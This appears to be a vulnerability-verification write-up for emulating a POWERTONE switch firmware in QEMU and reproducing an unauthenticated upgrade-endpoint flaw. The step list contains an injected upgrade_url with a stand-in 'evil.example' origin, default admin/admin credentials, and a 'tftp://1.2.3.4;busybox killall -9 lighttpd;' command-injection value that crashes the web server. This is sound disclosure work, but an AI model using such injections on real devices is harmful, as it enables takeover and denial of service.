# Emulation reproduction (B11-30, POWERTONE PWS-TS16G-250R v2.03.09)

Everything here is verifier-supplied; the vendor binaries are used unmodified.

## 1. Unpack (firmware file is only read)

- `SMRT` header: 0x40 bytes; LZMA payload starts at 0x40 (`lzma.decompress`).
- gzip stream inside the payload at 0x3ed27c → SVR4 newc cpio initramfs. Extract it with
  `cpio_extract.py <initramfs.cpio> <dir>` (plain `cpio -i` fails on the host: no `mknod`).
- `<dir>/sqfs.img` → `unsquashfs -d rootfs sqfs.img` (SquashFS 4.0 / xz).

## 2. Merge

The initramfs symlinks point into `/sqfs` (`/bin/lighttpd -> /sqfs/bin/lighttpd`,
`/home/web -> /sqfs/home/web`, `/lib/libsal.so.0 -> /sqfs/lib/libsal.so.0`, …), so the
emulation root is the initramfs tree with the SquashFS content placed under `sqfs/`.

## 3. Build the bootstrap helper

`initd` cannot run in QEMU (it needs the Realtek switch drivers and dies with SIGSEGV in
`libsal` `sys_user_portview_init`), so the SysV-SHM configuration database
(`ftok("/cfgshm", 1)`) and the factory account are created by a helper that calls the
vendor's own `cfg_init()` and `fds_sys_localuser_dfltEntry_init()` and then stays alive
(CGI processes only attach to an existing segment).

```
clang --target=mips-linux-gnu -march=mips32r2 -mabi=32 -EB -O2 -fno-pic -mno-abicalls -c helper.c -o helper.o
clang --target=mips-linux-gnu -march=mips32r2 -mabi=32 -EB -fno-pic -mno-abicalls -c start.S -o start.o
ld.lld -o _emu_helper start.o helper.o --allow-shlib-undefined \
       --dynamic-linker /lib/ld-uClibc.so.0 -e _start \
       rootfs/lib/libsal.so.0.0 rootfs/lib/libcfg.so.0.0 rootfs/lib/libcfgtbl.so.0.0 \
       rootfs/lib/libglue.so.0.0 rootfs/lib/libfds.so.0.0 rootfs/lib/libcmd.so.0.0 \
       rootfs/lib/libclicmd.so.0.0 rootfs/lib/libvty.so.0.0 initrd/lib/libpthread.so.0 \
       rootfs/lib/libcustom.so.0.0 rootfs/lib/libssl.so.1.1 initrd/lib/libcrypt.so.0 \
       rootfs/lib/libcrypto.so.1.1 rootfs/lib/libcJSON.so.0.0 initrd/lib/libm.so.0 \
       initrd/lib/libgcc_s.so.1 initrd/lib/libc.so.0
cp _emu_helper <merged_rootfs>/opt/_emu_helper
```

## 4. Run

```
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
cd ~/IotAgentQemu
~/.conda/envs/iotverify/bin/python <report_dir>/poc/emu/emu_drive.py \
    --rootfs <merged_rootfs> --steps <report_dir>/poc/emu/steps.json --json <out.json>
```

`emu_drive.py` boots the rootfs once through the IotAgentQemu `FamilyLiveRuntime`
(mipseb profile, one VM), runs the ordered guest commands / raw HTTP probes of
`steps.json`, writes the captured output as JSON and closes the VM.

`steps.json`: remount `/` read-write and `touch /cfgshm`; start the helper; write
`/tmp/lc.conf` (the file `polld` would generate at boot, reconstructed from its format
strings — see `lc.conf`); start `/bin/lighttpd`; then

1. `GET /login.html`
2. upgrade request before any login → rejected
3. `POST /api/login.cgi` `admin`/`admin` → `login ok.`
4. `POST /api/login.cgi` wrong password → rejected
5. upgrade request with the injected `upgrade_url` (no Cookie, `Origin: http://evil.example`)
6. guest console: `ls -la /tmp/s; grep -E "^(Name|Uid|Gid):" /tmp/s; cat /tmp/apiLogin_info_webapi_*`
7. same request with a Firefox User-Agent → rejected
8. upgrade request with `tftp://1.2.3.4;busybox killall -9 lighttpd;/x.bix` → server dies
9. `GET /login.html` → no response; guest console shows that `lighttpd` is gone

Serial console commands are limited to 180 bytes per line by the harness.
